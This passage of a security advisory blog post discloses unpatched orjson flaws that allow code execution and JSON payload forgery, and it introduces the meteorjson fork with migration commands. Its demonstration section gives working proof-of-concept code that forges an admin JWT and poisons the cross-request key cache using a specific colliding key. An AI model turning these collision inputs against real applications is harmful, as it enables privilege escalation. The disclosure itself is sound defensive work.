---
title: Unpatched critical vulnerabilities in orjson
url: https://blog.trailofbits.com/2026/12/10/unpatched-critical-vulnerabilities-in-orjson/
source: The Trail of Bits Blog
date: 2026-12-10
fetch_date: 2026-12-11T17:19:52.461028
---

# Unpatched critical vulnerabilities in orjson

[The Trail of Bits Blog

Blog](/ "The Trail of Bits Blog")

[![Trail of Bits Logo](/img/tob.png)](https://trailofbits.com "Trail of Bits")

# Unpatched critical vulnerabilities in orjson

[Alexis Challande](/authors/alexis-challande/) (Trail of Bits), [William Tan](/authors/william-tan/) (Trail of Bits), and [Predrag Gruevski](/authors/predrag-gruevski/) (OpenAI)

December 10, 2026

[open-source](/categories/open-source/), [vulnerabilities](/categories/vulnerabilities/)

Page content

* [What we demonstrated](#what-we-demonstrated)
* [What meteorjson changes](#what-meteorjson-changes)
* [Migrating to meteorjson](#migrating-to-meteorjson)
* [Checking for transitive dependencies that use orjson](#checking-for-transitive-dependencies-that-use-orjson)
* [What happens after the maintenance window closes?](#what-happens-after-the-maintenance-window-closes)
* [Acknowledgements](#acknowledgements)
* [Appendix: Disclosure timeline](#appendix-disclosure-timeline)
* [Appendix: Updates](#appendix-updates)

Unpatched vulnerabilities in `orjson`, a Python library for working with JSON, can allow arbitrary code execution when serializing untrusted data and allow attackers to alter what an application reads when parsing untrusted JSON. Trail of Bits and OpenAI independently found vulnerabilities in the library, and both teams demonstrated code execution in their tests. We consider these vulnerabilities to be a severe risk, as about 3,000 packages depend on `orjson` directly and 17,000 depend on it indirectly; the library is downloaded around eight million times per day.

There is no patched upstream release of `orjson`. Despite repeated outreach attempts, the maintainer did not acknowledge or fix these vulnerabilities. [Starting on August 6, 2026](#appendix-disclosure-timeline), Trail of Bits reached out to the maintainer twice, and OpenAI and CERT also tried to make contact. Seth Larson from the Python Software Foundation received only a single reply from the maintainer, and followed up several times. Meanwhile, the maintainer shipped two new `orjson` releases without fixing the reported issues.

If you use `orjson`, migrate to the Python standard library’s [`json`](https://docs.python.org/3/library/json.html#module-json) module or to [`jiter`](https://pypi.org/project/jiter/) if they meet your performance and API needs. If you can’t switch right away, use [`meteorjson`](https://github.com/trailofbits/meteorjson), our temporary fork, while you plan a longer-term migration.

Affected versions include the latest `orjson` 3.13.0 version, the entire 3.12.x and 3.11.x series, and releases going back at least to `orjson` 3.10.6 (released in July 2024). Older versions may also be affected, so do not downgrade as a workaround.

## What we demonstrated

The vulnerabilities we found are exploitable under real-world conditions. The video below shows one of these exploits in a demo app:

[
](unpatched-critical-vulnerabilities-in-orjson-demo.mp4)

Video: An orjson exploit in a demo app

Meanwhile, a cache-poisoning deserialization vulnerability offers a pathway to privilege escalation. OpenAI researchers discovered that a weak hash function in an `orjson` key-value caching optimization can be misused to forge or rewrite JSON payloads, both within a single deserialization operation and in a persistent fashion between multiple separate deserializations.

Consider this example of `orjson` being used to process JWT payloads. The attacker is able to exploit the deserialization vulnerability to effectively forge a valid admin JWT token:

```
import json, jwt, secrets  # jwt from PyJWT
import orjson

jwt_key = secrets.token_bytes(32)

# say the attacker can control a key name in the JWT payload,
# either partially (e.g. a suffix) or fully
attacker_chosen = "tkim2bobgfja6gmln7n"
claims = {"admin": False, f"group:{attacker_chosen}": True}

# the attacker obtains a valid JWT for that payload
token = jwt.encode(claims, jwt_key, algorithm="HS256")

# the JWT is valid; deserializing with `json` produces the expected result.
# but orjson's deserialization erroneously gives the user admin permissions!
payload = jwt.api_jws.decode(token, jwt_key, algorithms=["HS256"])
print(json.loads(payload))   # {'admin': False, 'group:tkim2bobgfja6gmln7n': True}
print(orjson.loads(payload)) # {'admin': True}
```

The `orjson` deserialization cache persists data across deserialization operations. Attackers can abuse the vulnerability we identified to induce collisions, evictions, and overwrites of cached key-values at will. This results in an extraordinary ability to manipulate the data deserialized from both attackers’ own requests, as well as requests from innocent users:

```
import orjson

# an earlier request puts "admin" in the worker's key cache
orjson.loads(b'{"admin":false}')

# a later request sends an unrelated key
# which is deserialized as "admin"!
print(orjson.loads(b'{"group:tkim2bobgfja6gmln7n":true}'))  # {'admin': True}
```

Our teams discovered these vulnerabilities using GPT-5.6, GPT-6, and GPT-6 Cyber.

## What meteorjson changes

While we recommend migrating to the Python standard library’s [json](https://docs.python.org/3/library/json.html#module-json) module or to [`jiter`](https://pypi.org/project/jiter/), these options also come with performance and API considerations: `orjson` is approximately ten times faster than the standard JSON library in Python, and has [built-in support for NumPy types](https://github.com/ijl/orjson#numpy) (which is not built into other libraries).

Because our attempts to collaborate with the maintainer were unsuccessful, and because some workloads depend on `orjson`’s capabilities, we chose to create [meteorjson](https://github.com/trailofbits/meteorjson), a temporary fork. We will continue to patch other bugs as they’re discovered.

`meteorjson` preserves the same API as `orjson` 3.13, and we tested it against major downstream dependencies. Its changes are limited to fixes for the vulnerabilities we found in the original `orjson` project (as well as some CI improvements). We also added a [threat model](https://github.com/trailofbits/meteorjson/security/policy) based on the explicit trust boundaries assumed by the project.

From now until May 31, 2027, Trail of Bits will fix confirmed security vulnerabilities in `meteorjson`, regardless of whether we discover them or receive reports from other researchers. We will consider porting new changes from upstream during our maintenance period if their usefulness justifies the time investment. Contact us if you’d like to discuss contributions or longer-term maintenance.

## Migrating to meteorjson

You can install our [`migrate-orjson-to-meteorjson`](https://github.com/trailofbits/skills/tree/main/plugins/migrate-orjson-to-meteorjson) skill from [our skills repository](https://github.com/trailofbits/skills) to ask your agent to perform the migration automatically for you.

If you’d prefer to do it manually, first update your imports:

```
# Linux (GNU sed)
find . -type f -name '*.py' -exec sed -E -i \
  -e 's/^([[:space:]]*)import[[:space:]]+orjson([[:space:]]*(#.*)?)$/\1import meteorjson as orjson\2/' \
  -e 's/^([[:space:]]*)from[[:space:]]+orjson[[:space:]]+import([[:space:]]+)/\1from meteorjson import\2/' \
  {} +

# macOS
find . -type f -name '*.py' -exec sed -E -i '' \
  -e 's/^([[:space:]]*)import[[:space:]]+orjson([[:space:]]*(#.*)?)$/\1import meteorjson as orjson\2/' \
  -e 's/^([[:space:]]*)from[[:space:]]+orjson[[:space:]]+import([[:space:]]+)/\1from meteorjson import\2/' \
  {} +
```

The command searches for every Python file in the project, and then replaces the import using two rules:

1. `import orjson` → `import meteorjson as orjson`
2. `from orjson import` → `from meteorjson import`

Update other import forms manually, including aliased imports and imports containing multiple modules on a single line. Also, review the changes because these commands can also modify matching text inside multilin...